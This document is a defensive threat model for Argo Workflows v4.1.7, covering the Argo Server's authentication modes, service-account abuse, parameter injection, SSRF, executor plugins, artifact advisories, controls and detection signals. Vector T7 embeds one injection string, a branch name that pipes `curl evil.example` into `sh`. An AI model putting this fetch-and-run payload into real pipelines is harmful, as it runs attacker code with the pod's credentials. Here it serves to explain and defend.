#argocd #security #threat-model #multi-tenancy #secrets

# Threat model: Argo Workflows

> [!abstract] What you will learn
> - Why Argo Workflows is, in its own docs' words, "a Pod controller", and what that means for anyone who can create a Workflow: any image, any pod spec the cluster admits, any service account in the namespace.
> - The assets: the workflow service accounts, the controller's and the Argo Server's cluster-wide roles, artifact repository credentials, the archive database, and the configuration in the controller's namespace.
> - Where the trust boundaries are: the Argo Server's authentication modes, the Workflow object as an instruction to create pods, webhooks into the events endpoint, egress from step pods and the agent pod, executor plugins, artifacts and the UI origin.
> - Fourteen attack vectors, each anchored in documented behaviour or a published Argo Workflows advisory with its fixed versions.
> - The controls at v4.1.7, where each one is enforced, how to check it, and the log lines and metrics that show each attack.
> - The risks that remain because running arbitrary pods is the product.

Argo Workflows runs pipelines as pods: the workflow controller turns each step into a pod, the Argo Server offers an API, a UI and a webhook endpoint, and an agent pod makes HTTP calls and runs executor plugins ([[01 - Workflow Concepts and Architecture]], [[02 - Template Types]]). CI pipelines, data jobs and machine-learning training all end up as Workflows, often submitted by people and systems that are not cluster administrators, and often with input that comes from a pull request or a webhook. This model follows the format of [[00 - How These Argo Threat Models Work]]. The individual mechanisms are explained in the Workflows chapters, linked from each row; this chapter arranges them as a threat model.

## The system under review

Ravi installs Argo Workflows v4.1.7 from the release cluster-install manifests in the `argo` namespace. Asha's team submits CI Workflows in the `ci` namespace; the data team uses `data`. The Argo Server is published at `workflows.example.com` behind an Ingress for the UI and for webhooks from `git.example.com`. Artifacts go to an S3-compatible bucket (S3 is Amazon's object storage API, which many stores implement), configured per namespace. The workflow archive is in PostgreSQL.

- **Workflow controller**: reconciles Workflows and creates pods in the Workflow's namespace. Its ClusterRole `argo-cluster-role` allows creating, updating and deleting pods and `pods/exec` in every namespace, reading ConfigMaps, ServiceAccounts and templates, and full control of Workflows and CronWorkflows (`manifests/cluster-install-no-crds/workflow-controller-rbac/workflow-controller-clusterrole.yaml`).
- **Argo Server**: API and UI on port 2746. Its ClusterRole allows creating and deleting Workflows, templates, CronWorkflows, WorkflowEventBindings, EventSources and Sensors in every namespace, `get` and `create` on Secrets, and `get`, `list`, `watch` and `delete` on pods, `pods/exec` and `pods/log` (`manifests/cluster-install-no-crds/argo-server-rbac/argo-server-clusterole.yaml`). Default `--auth-mode` is `client` (`cmd/argo/commands/server.go`) ([[10 - The Argo Server]]).
- **Workflow pods**: an `init` and `wait` executor beside the user's `main` container, running as the Workflow's service account ([[09 - Executors, the Pod Model and Security Context]]).
- **Agent pod**: one per Workflow that uses HTTP or plugin templates. It runs as the Workflow's service account, makes the HTTP requests, and carries one sidecar per executor plugin ([[02 - Template Types]]).

**In scope:** the Argo Server and its authentication, submission of Workflows and templates, the pods the controller creates, the agent pod and executor plugins, the events endpoint and its webhook interceptor, artifacts and their credentials, the archive, and the controller's configuration. **Out of scope, with the chapter or model that covers it:** Argo Events EventSources and Sensors that create Workflows ([[08 - Threat Model - Argo Events Webhooks]]); Argo CD deploying Workflow definitions or creating Workflows through resource actions ([[03 - Threat Model - Argo CD Control Plane]], [[10 - Resource Actions]]); the images your steps run, and signing them ([[02 - Supply Chain and Source Integrity]]).

**Assumptions.** v4.1.7 cluster install with its defaults: `--auth-mode=client`, `--secure=true` with a self-signed certificate, no SSO (single sign-on through an OpenID Connect identity provider, IdP) until configured, no workflow restrictions, executor plugins off (`ARGO_EXECUTOR_PLUGINS` unset), the standard executor image (which runs as root unless a security context says otherwise: "By default, workflows pods run as `root`", `docs/security.md`), service account tokens mounted into `main`. The release manifests ship no NetworkPolicies. The cluster enforces whatever Pod Security admission the platform team set; the model says where that matters.

The data flow diagram. Flows F1 to F11; boundaries B1 to B8 are listed under "Trust boundaries".

```mermaid
flowchart LR
    subgraph EXT["Zone: outside the cluster"]
        U(["Asha, CI, browsers"])
        WH(["git.example.com webhooks"])
        NET(["Internet and internal services"])
        S3[("Artifact bucket")]
        DB[("Archive database")]
    end
    subgraph ARGO["Zone: argo namespace"]
        AS["argo-server :2746"]
        WC["workflow-controller"]
        CM[("controller ConfigMap, plugin ConfigMaps")]
    end
    subgraph TEN["Zone: ci namespace"]
        WF[("Workflows, templates, Secrets, ServiceAccounts")]
        POD["Step pods: init, main, wait"]
        AG["Agent pod and plugin sidecars"]
    end
    K8S["Kubernetes API"]
    U -->|"F1 UI, API, CLI with token or SSO cookie"| AS
    U -->|"F3 kubectl, GitOps"| K8S
    WH -->|"F4 POST /api/v1/events"| AS
    AS -->|"F2 as caller or mapped SA"| K8S
    K8S --- WF
    CM -->|"F5 config and plugins"| WC
    WC -->|"F6 create pods, agent pod"| POD
    WC -->|"F6"| AG
    POD -->|"F7 SA token calls"| K8S
    AG -->|"F8 HTTP templates, plugin calls"| NET
    POD -->|"F8 any egress"| NET
    POD -->|"F9 artifacts with repo credentials"| S3
    AS -->|"F10 archive, artifact streaming"| DB
    AS -.->|"F10"| S3
    AS -->|"F11 UI renders artifacts and node data"| U
```

Two facts shape the model. First, the security docs say it plainly: "if the user has permission to create a workflow in a namespace, then it is OK to create pods or anything else for them in that namespace", and "There is no restriction on which service account in a namespace may be used" (`docs/security.md`). Workflow RBAC (Kubernetes role-based access control) is pod RBAC. Second, the Argo Server holds a broader role than most of its users. Whenever a request runs as the server instead of as the caller, through `server` mode, SSO without RBAC, or an authorization bug, the caller gets the server's role.

## Assets

| ID | Asset | Why it matters |
|---|---|---|
| A1 | Service accounts in workflow namespaces and their tokens | Every step runs as one; the token is mounted into `main` by default |
| A2 | The controller's `argo-cluster-role`: pods and `pods/exec` in every namespace | Whoever steers the controller creates pods anywhere it manages |
| A3 | The Argo Server's ClusterRole: Workflows, templates, EventSources and Sensors everywhere, `get` on Secrets, `pods/exec` | Whoever acts as the server inherits it |
| A4 | Secrets in workflow namespaces: artifact repository credentials, Git credentials, webhook client Secret `argo-workflows-webhook-clients`, service account token Secrets used by SSO RBAC and webhooks | Data access, and impersonation of the mapped service accounts |
| A5 | Artifacts and the bucket they live in | Build outputs, models and data; inputs to later steps and deployments |
| A6 | The archive database and offloaded node status | Every finished Workflow's spec, parameters and outputs, for every namespace |
| A7 | Controller configuration in `argo`: `workflow-controller-configmap` (executor image, defaults, restrictions, SSO), plugin ConfigMaps | Decides what every pod looks like and who may log in |
| A8 | The SSO session key (Secret `sso`) and session cookies | Decrypts and mints Argo Server sessions |
| A9 | Availability of the controller and the cluster's capacity | One crash or one flood stops every team's pipelines |
| A10 | Audit trail: creator labels, server logs, Kubernetes audit log | Needed to say who ran what |

## Actors

| ID | Actor | Position and capability |
|---|---|---|
| P1 | Ravi, platform administrator | Cluster-admin; owns the `argo` namespace |
| P2 | Asha, CI user | Can create Workflows in `ci`, through the Argo Server with SSO |
| P3 | Workflow controller and Argo Server | Their ServiceAccounts with the ClusterRoles above |
| M1 | Mallory on the internet | Can reach `workflows.example.com` if it is public; has no account |
| M2 | Mallory as a submitter in one namespace | Can create Workflows in `ci` (Kubernetes RBAC or a mapped SSO account), but not templates or Secrets |
| M3 | Mallory who controls workflow input | Writes a branch name, commit message or webhook payload that ends up as a parameter, or a file that ends up as an input artifact |
| M4 | Mallory with ConfigMap or template write access in a namespace | Can create WorkflowTemplates or ConfigMaps (including plugin ConfigMaps) in `ci` |
| M5 | Mallory with read access to pods and logs | `get` on `pods/log` in `ci` or `argo`, for example a support role |
| M6 | Mallory who can write to the artifact bucket or an external input location | Can plant objects that steps download |

## Trust boundaries

| ID | Boundary | Flows that cross it | What the receiving side must not assume |
|---|---|---|---|
| B1 | Clients to the Argo Server | F1, F2 | That a request carrying something token-shaped comes from a valid identity; that the server's own role is what the caller should get |
| B2 | Submitters to the controller (the Workflow object) | F3, F6 | That a Workflow describes a safe pod; that the service account it names is meant for the submitter |
| B3 | Webhook senders to the events endpoint | F4 | That a payload is signed, small, or that its fields are safe to paste into a command |
| B4 | Workflow pods to the network | F8 | That egress from step and agent pods only reaches what the step needs |
| B5 | Namespace configuration to the controller | F5, F6 | That ConfigMaps labelled as plugins, or the controller's own ConfigMap, were written by administrators |
| B6 | Pods and the server to the artifact repository and archive | F9, F10 | That an artifact's content or keys are safe to extract; that credentials stay out of logs |
| B7 | Step code to the Kubernetes API | F7 | That `main` only does what the Workflow author intended with the mounted token |
| B8 | Artifact and node content to the UI origin | F11 | That HTML or text from a step is inert in the user's browser |

## Attack vectors

| ID | Boundary, STRIDE | Attack vector | Assets |
|---|---|---|---|
| T1 | B1; S, E | **Requests running as the server.** With `--auth-mode=server` (alone or with `client`), a request with no credential runs as the Argo Server's ServiceAccount. Mallory (M1) creates a Workflow in any namespace with any service account there. GHSA-rc7p-gmvh-xfx2 ("Attack on Kubernetes via Misconfigured Argo Workflows", patched version v3.0.0, the release that made `client` the default) describes internet-exposed servers used this way. SSO with `rbac.enabled` false does the same for every logged-in user ("using the default service account for user") | A3, then A1, A4 |
| T2 | B1; S, I | **Authorization gaps in `client` mode.** Endpoints that answer from the server's caches or database instead of calling Kubernetes as the caller have repeatedly accepted fake or wrong tokens: GHSA-hhfc-p593-43hf (fake token in `client` mode, fixed in 4.1.4 and 4.0.12), GHSA-h36c-m3rf-34h9 (CVE-2024-53862, archived Workflows), GHSA-56px-hm34-xqj5 (CVE-2026-28229, WorkflowTemplates), GHSA-xchc-cqwg-g76q (CVE-2026-42297, sync limits in ConfigMaps with "zero authorization checks"), GHSA-q65w-j2vp-47c4 (cross-namespace archive listing), GHSA-m3m4-54f5-4wj2 (archived names enumerable). Since 4.1.4 every client-mode request first passes a `SelfSubjectReview` | A3, A6 |
| T3 | B1; E | **SSO identities mapped too broadly.** SSO RBAC picks a service account by an `expr` rule over the session's claims; a catch-all rule with write permissions, a group that users can join, or namespace delegation that hands a namespace owner's rule precedence grants more than intended. Groups are fixed at login until `sessionExpiry` (default 10 hours), and there is no per-user revocation ([[10 - The Argo Server]]) | A1, A3 |
| T4 | B2; E | **Submit means pods with any service account.** Mallory (M2) submits a Workflow with `serviceAccountName` set to the most powerful account in `ci`, a `hostPath` volume, `privileged: true` or `hostNetwork`, or an image of her choice. Argo Workflows "does not attempt to restrict or prevent this" (`docs/security.md`); only Pod Security admission and the namespace's service accounts bound it | A1, A4 |
| T5 | B2, B5; E | **Submitting in the controller's namespace.** "If you allow users to create workflows in the controller's namespace (typically `argo`), it may be possible for users to modify the controller itself" (`docs/security.md`): a pod there can use the namespace's service accounts and read or change `workflow-controller-configmap`, which sets the executor image for every pod in every namespace | A2, A7 |
| T6 | B2; T, E | **Escaping workflow restrictions.** `templateReferencing: Strict` or `Secure` is meant to limit submitters to approved WorkflowTemplates. Three advisories let a submitter override the template's pod settings anyway: GHSA-3wf5-g532-rcrr (CVE-2026-31892, `podSpecPatch`, fixed in 4.0.2 and 3.7.11), GHSA-3775-99mw-8rp4 (CVE-2026-42296, `hostNetwork`, `securityContext`, `serviceAccountName`, fixed in 4.0.5 and 3.7.14), GHSA-48p8-g2fx-3wwm (CVE-2026-54526, `artifactGC.podSpecPatch`, fixed in 4.0.6 and 3.7.15). Restrictions also protect nothing if submitters can edit the templates (M4) ([[08 - Synchronization, Parallelism and Workflow Restrictions]]) | A1, A4 |
| T7 | B3, B2; T, E | **Parameter injection into commands.** Simple substitution escapes values for JSON, "but it does nothing for the shell" ([[04 - Parameters, Variables and Expressions]]). A branch named `x;curl evil.example\|sh` from a webhook payload, a commit message, or any argument Mallory (M3) controls, pasted into `source:` or `args:`, runs her command in the pod with its service account. GHSA-h563-xh25-x54q ("Workflow re-write vulnerability using input parameter", fixed in v3.1.6) showed input parameters rewriting the workflow through expression templates | A1, A4, A5 |
| T8 | B3; S, D | **The events endpoint.** `POST /api/v1/events/{namespace}/{discriminator}` runs as the caller. For unauthenticated webhooks the interceptor checks signatures against `argo-workflows-webhook-clients` and, on a match, injects the mapped service account's token; that account's RBAC (list bindings, get templates, create Workflows) is what an attacker with the shared secret gets. Before the 2 MiB body limit, an unauthenticated body exhausted memory (GHSA-jcc8-g2q4-9fxq, CVE-2026-42294, fixed in 4.0.5 and 3.7.14). With `server` mode enabled, an unsigned request falls through to the server's identity (T1) | A3, A9 |
| T9 | B4; I, T | **Server-side request forgery from the agent and step pods.** HTTP templates send the request from the agent pod, with headers from Secrets the Workflow's service account can read, to any URL the author writes; `insecureSkipVerify: true` turns off TLS checks for that request. Executor plugins also make their calls from the agent pod. Any step pod can open connections too. With no NetworkPolicy shipped, a Workflow author reaches cloud metadata endpoints, internal services and the Kubernetes API from inside the cluster | A1, A4 |
| T10 | B5; E, T | **Executor plugins.** When plugins are enabled, the controller loads them from ConfigMaps labelled `workflows.argoproj.io/configmap-type=ExecutorPlugin` in the Workflow's namespace and in the installation namespace, and a plugin in the Workflow's namespace wins a name clash (`docs/executor_plugins.md`, `getExecutorPlugins` in `workflow/controller/agent.go`). Anyone who can create ConfigMaps in a namespace (M4) adds sidecars to its agent pods; an administrator's plugin in `argo` runs inside every namespace's agent pods. `ARGO_WORKFLOW_LEVEL_EXECUTOR_PLUGINS=true` (v4.1) lets the Workflow spec itself define plugin sidecars | A1, A4 |
| T11 | B6, B8; I, T, E | **Artifact credentials and artifact content.** Repository credentials have been written to logs readable by anyone with `pods/log` (M5): GHSA-c2hv-4pfj-mm2r (CVE-2025-62157, controller logs, fixed in 3.7.3 and 3.6.12) and GHSA-7vf8-2cr6-54mf (CVE-2026-42295, executor logs, fixed in 4.0.5). Malicious archives wrote outside the extraction directory: GHSA-p84v-gxvw-73pf (CVE-2025-62156), GHSA-xrqc-7xgx-c9vh (CVE-2025-66626, symlinks), GHSA-vm9v-p987-xm32 (traversal in cloud object keys, fixed in 4.1.4 and 4.0.12). Artifacts rendered in the UI ran script in the server's origin, which is cross-site scripting (XSS): GHSA-cmv8-6362-r5w9 (CVE-2022-29164), GHSA-cv78-6m8q-ph82 (CVE-2026-23960); the SSO cookie is not `HttpOnly` by design, so script on the origin can read sessions | A4, A5, A8, then A1 |
| T12 | B7; E | **Step code with the pod's token.** The `main` container gets the service account token unless `automountServiceAccountToken: false` is paired with `executor.serviceAccountName`. A compromised dependency, an injected command (T7) or a malicious image uses that token for whatever the account may do: often patching pods, reading Secrets, or creating more Workflows | A1, A4 |
| T13 | B2; D | **Crashing or flooding the controller.** One pod with a malformed `workflows.argoproj.io/pod-gc-strategy` annotation crashed the controller in a loop (GHSA-5jv8-h7qh-rf5p, CVE-2026-40886, fixed in 4.0.5 and 3.7.14); daemon Workflows triggered a race that crashed it (GHSA-ghjw-32xw-ffwr, CVE-2024-47827). Without advisories: thousands of Workflows or a fan-out of thousands of pods, with no `parallelism` or namespace limits, starve every team | A9 |
| T14 | B1, B2; R | **Unattributable runs.** Creator labels are set by the Argo Server, but anyone with Kubernetes access sets any labels with `kubectl`. In `server` mode and SSO without RBAC, the Kubernetes audit log sees only the server; with SSO RBAC it sees the mapped service account, and only the server log line "selected SSO RBAC service account for user" names the person. The server does not log client IP addresses | A10 |

## Impact

Ratings follow [[00 - How These Argo Threat Models Work]], applied to the v4.1.7 cluster install with the defaults listed under the assumptions and the server published through an Ingress.

| ID | If the attack succeeds | Likelihood | Impact |
|---|---|---|---|
| T1 | Anyone who reaches the server creates pods in any namespace with any service account | Low at v4.1.7 defaults; High where `server` mode or SSO without RBAC is configured | Critical |
| T2 | Reading or changing data across namespaces without valid credentials | Medium on unpatched releases; Low at v4.1.7 | Medium to High |
| T3 | SSO users act with a broader service account than intended, for up to the session lifetime | Medium | High |
| T4 | Any submitter becomes the namespace's most powerful service account, or the node if admission allows | High: it is the design | High, Critical where a namespace holds cluster-wide accounts or admission allows privileged pods |
| T5 | Every Workflow pod in the cluster runs an image Mallory chooses | Low: needs submit rights in `argo` | Critical |
| T6 | A template-only submitter runs arbitrary pod specs | Medium on unpatched releases; Low at v4.1.7 with template RBAC | High |
| T7 | Commands run in the step pod as its service account | High wherever pipelines paste parameters into shell | High |
| T8 | Workflows triggered by forgers holding the shared secret; server memory exhausted on old releases | Medium | Medium to High |
| T9 | Internal services and metadata endpoints reached from the cluster | High: no NetworkPolicy by default | High |
| T10 | Code beside every agent pod, with the Workflow's service account | Low: plugins are off by default | High |
| T11 | Artifact bucket credentials leaked, step pods taken over by planted archives, UI sessions stolen | Medium on unpatched releases | High |
| T12 | The step's service account used by attacker code | High: token mounted by default | Medium to High |
| T13 | All pipelines stop | Medium | Medium |
| T14 | No credible answer to "who ran this" | High by default | Medium |

## Controls

| ID | Vectors | Control | Enforced at | How to test it |
|---|---|---|---|---|
| C1 | T1, T8 | **Never let requests run as the server.** Keep `--auth-mode=client`, add `sso` with `rbac.enabled: true`; never add `server` on a hosted server unless its role is read-only, as `docs/security.md` suggests for a read-only UI. Do not copy the quick-start manifests, which enable `server` | Argo Server (B1) | The server log has no "You are running without client authentication"; a request with no `Authorization` header gets `Unauthenticated` |
| C2 | T2, T6, T8, T11, T13 | **Run a patched release.** The fixes cited here are in 4.1.4 (fake-token and archive issues, cloud artifact traversal; most also in 4.0.12), 4.0.5 (webhook body limit, executor credential logging, pod-gc crash, sync-limit authorization, the second restriction bypass; most also in 3.7.14) and 4.0.6 and 3.7.15 (artifact-GC bypass); v4.1.7 has all of them ([[09 - Past Argo Advisories and What They Teach]]) | Operations | The running image tag is v4.1.7 or later on the 4.1 line |
| C3 | T3 | **Narrow SSO RBAC.** One service account per role, rules over groups only administrators control, a read-only catch-all at the lowest precedence or none, short `sessionExpiry`, `SSO_DELEGATE_RBAC_TO_NAMESPACE` only where namespace owners are trusted with their own mapping | Argo Server and IdP (B1) | The log line "selected SSO RBAC service account for user" for a test user names the expected account |
| C4 | T4, T5, T12 | **Namespaces as the unit of trust.** No tenant submits in `argo`; no powerful service account lives in a namespace where untrusted users submit; each Workflow names a dedicated account with only `workflowtaskresults` `create` and `patch` plus what its steps need; never rely on `default` ("We do not recommend using the `default` service account in production") | Kubernetes RBAC (B2) | `kubectl auth can-i create workflows -n argo --as=<developer>` answers `no`; every service account in tenant namespaces is listed with a purpose |
| C5 | T4, T6 | **Pod admission policy.** Enforce the Restricted Pod Security Standard on workflow namespaces, with pod and executor security contexts that meet it (non-root executor image `argoexec:<version>-nonroot`, `executor.securityContext`, `mainContainer` defaults, `workflowDefaults`) ([[09 - Executors, the Pod Model and Security Context]]) | Kubernetes admission (B2) | A Workflow with `privileged: true` is refused at pod creation, and the node shows the admission error |
| C6 | T6 | **Workflow restrictions with protected templates.** `workflowRestrictions: templateReferencing: Secure` (or `Strict`), submitters with `create` on Workflows and only `get` and `list` on WorkflowTemplates and ClusterWorkflowTemplates; templates managed through Git and reviewed | Controller and Kubernetes RBAC (B2) | A Workflow without `workflowTemplateRef` goes to `Error`; one with a `podSpecPatch` fails with "fields [...] are not permitted when using workflowTemplateRef with templateReferencing restriction" |
| C7 | T7 | **Treat parameters as untrusted text.** Pass values to scripts as environment variables and quote them; validate branch names and similar values against a pattern in the first step or in the WorkflowEventBinding selector; never paste payload fields into `source:` or `args:` | Template authors (B3) | A review finds no `{{inputs.parameters...}}` or `{{workflow.parameters...}}` inside shell source |
| C8 | T8 | **Signed webhooks, narrow mapped accounts.** Configure `argo-workflows-webhook-clients` per namespace with a strong secret per sender; map each to a service account that can only `list` WorkflowEventBindings, `get` the intended templates and `create` Workflows; enable `--event-async-dispatch` only with the queue sized; publish only `/api/v1/events/` and the UI paths you need; rate-limit at the Ingress and set `IP_KEY_FUNC_HEADERS` behind a proxy | Argo Server and Ingress (B3) | A request with a wrong signature gets 403 `failed to process webhook request` |
| C9 | T9 | **Egress policy for workflow pods.** Default-deny egress NetworkPolicy in workflow namespaces, with explicit allowances; a separate policy for agent pods selected by `workflows.argoproj.io/component: agent` (the label exists "to identify agent pods and use a different NetworkPolicy on them"); block cloud metadata addresses; forbid `insecureSkipVerify` in review | Network (B4) | From a test Workflow's agent pod, an HTTP template to `169.254.169.254` or an internal service fails |
| C10 | T10 | **Executor plugins under administrator control.** Leave `ARGO_EXECUTOR_PLUGINS` and `ARGO_WORKFLOW_LEVEL_EXECUTOR_PLUGINS` unset unless needed; if enabled, deny tenants `create` on ConfigMaps or deny the plugin label with admission policy; plugins check the `Authorization` header against `/var/run/argo/token`; review plugin images like controller images | Controller configuration and admission (B5) | `kubectl get cm -A -l workflows.argoproj.io/configmap-type=ExecutorPlugin` lists only reviewed plugins |
| C11 | T11 | **Artifact hygiene.** Key-only artifacts with per-namespace repositories and credentials scoped to a bucket prefix ([[05 - Artifacts and Artifact Repositories]]); restrict `pods/log` in `argo` and workflow namespaces; do not extract archives from locations untrusted users can write; serve the Argo Server on its own hostname and keep the artifact `Content-Security-Policy` defaults | Pods, bucket policy, server (B6, B8) | A step cannot list another namespace's prefix with its credentials |
| C12 | T12 | **No token in `main`.** `automountServiceAccountToken: false` with `executor.serviceAccountName`, set in `workflowDefaults` | Controller and pod spec (B7) | Inside `main`, `/var/run/secrets/kubernetes.io/serviceaccount/token` does not exist |
| C13 | T13 | **Capacity limits.** `parallelism` and `namespaceParallelism` in the controller ConfigMap, per-Workflow `parallelism`, ResourceQuota per namespace, `activeDeadlineSeconds` and `podGC` defaults ([[08 - Synchronization, Parallelism and Workflow Restrictions]], [[11 - Scaling and Operating Argo Workflows]]) | Controller and Kubernetes (B2) | Submitting more Workflows than the limit leaves the extra ones `Pending` |
| C14 | T14 | **Attribution.** Every person through SSO RBAC or their own token; Argo Server logs (with the SSO RBAC selection line) and Kubernetes audit logs shipped off the cluster; client IP addresses logged at the Ingress; treat creator labels as convenience | Server, Ingress, log pipeline (B1) | For one Workflow you can name the person, the service account and the source IP |
| C15 | T5, T10 | **Protect the controller's namespace.** Only administrators write `workflow-controller-configmap`, the `sso` Secret and plugin ConfigMaps in `argo`; manage them through Git | Kubernetes RBAC (B5) | `kubectl auth can-i update configmaps -n argo --as=<developer>` answers `no` |

> [!danger] Production-critical
> Two defaults carry the most risk, and both are outside Argo's control: workflow pods run as root unless you set a security context, and the release manifests contain no NetworkPolicy. Together they mean a Workflow author can run a root container that talks to anything in the cluster network. Admission policy (C5) and egress policy (C9) are what turn "can submit a Workflow" into something smaller than "can run anything anywhere".

## Detection signals

| ID | Vectors | Signal | Where it comes from |
|---|---|---|---|
| D1 | T1 | `You are running without client authentication` at start-up; `using the default service account for user` per SSO request | Argo Server logs (`cmd/argo/commands/server.go`, `server/auth/gatekeeper.go`) |
| D2 | T2 | Requests to archive, template, sync-limit or info endpoints from identities that never use the UI; `Unauthenticated` errors with "token not valid" in bursts | Argo Server logs; Ingress logs |
| D3 | T3 | `selected SSO RBAC service account for user` naming an account more privileged than the user's usual one, or `ssoDelegated` true where delegation is unexpected | Argo Server logs |
| D4 | T4, T5 | Workflow pods using service accounts other than the namespace's designated workflow account; pods in `argo` not owned by the controller or server; admission denials for privileged pods | Kubernetes audit log; Pod Security admission audit annotations |
| D5 | T6 | Workflows in `Error` with `fields [...] are not permitted when using workflowTemplateRef with templateReferencing restriction`; changes to WorkflowTemplates outside Git | Workflow status (`workflow/util/merge.go`); Kubernetes audit log |
| D6 | T7 | Step logs or exit codes showing unexpected commands; parameter values containing shell metacharacters (`;`, `\|`, `$(`) | Workflow parameters in the Workflow object or archive; pod logs |
| D7 | T8 | 403 responses with `failed to process webhook request`; a rate of Workflows labelled `workflows.argoproj.io/workflow-event-binding` far above the Git server's real event rate | Argo Server logs (`server/auth/webhook/interceptor.go`); Kubernetes events; Ingress logs |
| D8 | T9 | Egress from pods labelled `workflows.argoproj.io/component: agent`, or from step pods, to metadata addresses, the Kubernetes API or internal services | Network flow logs |
| D9 | T10 | New or changed ConfigMaps with label `workflows.argoproj.io/configmap-type=ExecutorPlugin`; controller log `failed to convert configmap to plugin` | Kubernetes audit log; controller logs (`workflow/controller/controller.go`) |
| D10 | T11 | Credential-shaped strings in controller or executor logs; bucket access from addresses outside the cluster; artifacts with traversal paths or symlinks | Log scanning; object store access logs |
| D11 | T12 | Kubernetes API calls by workflow service accounts that their Workflows do not need (Secrets reads, pod patches outside their own) | Kubernetes audit log |
| D12 | T13 | Controller restarts; `is_leader` flapping; `pods_gauge` and `total_count` rising steeply; `queue_depth_gauge` growing | Controller metrics (`docs/metrics.md`); pod restart counts |
| D13 | T14 | Workflows without `workflows.argoproj.io/creator` labels, or with creators that do not match the Kubernetes audit record of who created them | Workflow labels; Kubernetes audit log |

## Residual risks

| ID | Risk | Why it remains | Who accepts it |
|---|---|---|---|
| R1 | Anyone who can submit a Workflow in a namespace can run pods as any service account there (T4) | It is the documented design; "if you can do something insecure with a Job you can do the same thing with a Workflow" | Each namespace owner, with the platform team |
| R2 | The controller can create pods in every managed namespace, and the Argo Server can read Secrets by name cluster-wide (T1, T5) | The cluster install needs both; a namespace install narrows them at the cost of one controller per namespace | The platform owner |
| R3 | SSO sessions keep their groups until they expire, with no per-user revocation (T3) | Documented: "Argo does not support refresh-token-based mid-session revalidation" | The platform owner, by choosing `sessionExpiry` |
| R4 | Steps run third-party code (images, dependencies) with whatever the step's identity can reach (T12, T9) | Pipelines exist to run code; isolation bounds it | Each pipeline owner |
| R5 | The session cookie is readable by script on the server's origin, so any future XSS is a session theft (T11) | Deliberate, so the UI can read and write the token | The platform owner, by patching promptly |
| R6 | Authorization of archive and cache-backed endpoints is the server's own code, not Kubernetes (T2) | The archive is a database the server reads with its own credentials | The platform owner |

## Sources

- `argo-workflows` `docs/security.md` at v4.1.7
- `argo-workflows` `docs/executor_plugins.md` ("Configuration", "Discovery") at v4.1.7
- `argo-workflows` `docs/workflow-pod-security-context.md`, `docs/workflow-rbac.md`, `docs/workflow-restrictions.md`, `docs/argo-server-sso.md`, `docs/argo-server-auth-mode.md`, `docs/events.md`, `docs/metrics.md` at v4.1.7
- `argo-workflows` `cmd/argo/commands/server.go`, `NewServerCommand` flags and start-up warnings, at v4.1.7
- `argo-workflows` `server/auth/gatekeeper.go` (default service account and SSO RBAC log lines) at v4.1.7
- `argo-workflows` `server/auth/webhook/interceptor.go` (`maxWebhookSize`, 403 response) at v4.1.7
- `argo-workflows` `server/auth/sso/sso.go`, `HandleCallback` (cookie attributes), at v4.1.7
- `argo-workflows` `workflow/controller/agent.go`, `getExecutorPlugins`, at v4.1.7
- `argo-workflows` `workflow/controller/controller.go` (executor plugin ConfigMap informer) at v4.1.7
- `argo-workflows` `workflow/executor/agent.go`, `executeHTTPTemplateRequest`, and `pkg/apis/workflow/v1alpha1/http_types.go` (`InsecureSkipVerify`) at v4.1.7
- `argo-workflows` `workflow/util/merge.go`, `ValidateUserOverrides`, at v4.1.7
- `argo-workflows` `manifests/cluster-install-no-crds/workflow-controller-rbac/workflow-controller-clusterrole.yaml` and `manifests/cluster-install-no-crds/argo-server-rbac/argo-server-clusterole.yaml` at v4.1.7
- GitHub security advisories for `argoproj/argo-workflows`, fetched from https://api.github.com/repos/argoproj/argo-workflows/security-advisories (read 2026-11-30): GHSA-rc7p-gmvh-xfx2, GHSA-hhfc-p593-43hf, GHSA-h36c-m3rf-34h9 (CVE-2024-53862), GHSA-56px-hm34-xqj5 (CVE-2026-28229), GHSA-xchc-cqwg-g76q (CVE-2026-42297), GHSA-q65w-j2vp-47c4, GHSA-m3m4-54f5-4wj2, GHSA-3wf5-g532-rcrr (CVE-2026-31892), GHSA-3775-99mw-8rp4 (CVE-2026-42296), GHSA-48p8-g2fx-3wwm (CVE-2026-54526), GHSA-h563-xh25-x54q, GHSA-jcc8-g2q4-9fxq (CVE-2026-42294), GHSA-c2hv-4pfj-mm2r (CVE-2025-62157), GHSA-7vf8-2cr6-54mf (CVE-2026-42295), GHSA-p84v-gxvw-73pf (CVE-2025-62156), GHSA-xrqc-7xgx-c9vh (CVE-2025-66626), GHSA-vm9v-p987-xm32, GHSA-cmv8-6362-r5w9 (CVE-2022-29164), GHSA-cv78-6m8q-ph82 (CVE-2026-23960), GHSA-5jv8-h7qh-rf5p (CVE-2026-40886), GHSA-ghjw-32xw-ffwr (CVE-2024-47827)

## Key takeaways

- Argo Workflows is a pod controller: `create` on Workflows in a namespace is `create` on pods with any service account in that namespace.
- The Argo Server's role is broader than most users'. Every path that runs a request as the server (`server` mode, SSO without RBAC, an authorization bug) hands that role to the caller.
- Workflow restrictions limit which definitions run, and only if templates are protected and the release contains the three bypass fixes.
- Parameters are escaped for JSON, not for the shell. Webhook payloads and branch names pasted into scripts are command injection.
- HTTP templates and executor plugins make their calls from the agent pod, so egress policy for agent pods is a control, not an option. Plugins come from the Workflow's own namespace as well as the installation namespace.
- Artifacts are both a credential store and an input channel: credentials have leaked through logs, archives have escaped their directory, and HTML artifacts have run script in the UI origin.
- Pods run as root and the manifests ship no NetworkPolicy; admission and egress policy are the platform team's job.

## Common misconceptions

- **"Users can only create Workflows, not pods, so they are limited."** The controller creates the pods for them, with any service account in the namespace.
- **"The Argo Server enforces Kubernetes RBAC."** Only in `client` mode, or with SSO RBAC; in `server` mode and SSO without RBAC every caller is the server.
- **"`templateReferencing: Strict` makes Workflows safe."** It limits submitters to templates; it does not protect templates from edits or make a powerful template safe.
- **"HTTP templates run in the controller."** They run in the agent pod, in the Workflow's namespace, as the Workflow's service account.
- **"Executor plugins are installed by admins only."** A ConfigMap with the plugin label in the Workflow's namespace is a plugin too.
- **"Webhook signatures make the events endpoint safe."** They authenticate the sender; the mapped service account's RBAC and what the triggered template does with payload fields decide the damage.

## Self-check questions

1. Which two sentences in `docs/security.md` explain why `create` on Workflows is equivalent to running pods as any service account in the namespace?
2. With `--auth-mode=sso` and `--auth-mode=server` both enabled, what identity does a request with `Authorization: Bearer garbage` run as, and why?
3. A team relies on `templateReferencing: Strict`. Name two things it does not protect against, even on v4.1.7.
4. Where do HTTP template requests come from, and which label lets you write a NetworkPolicy just for that source?
5. A tenant can create ConfigMaps in their namespace and plugins are enabled. What can they do, and which documented rule makes it possible?
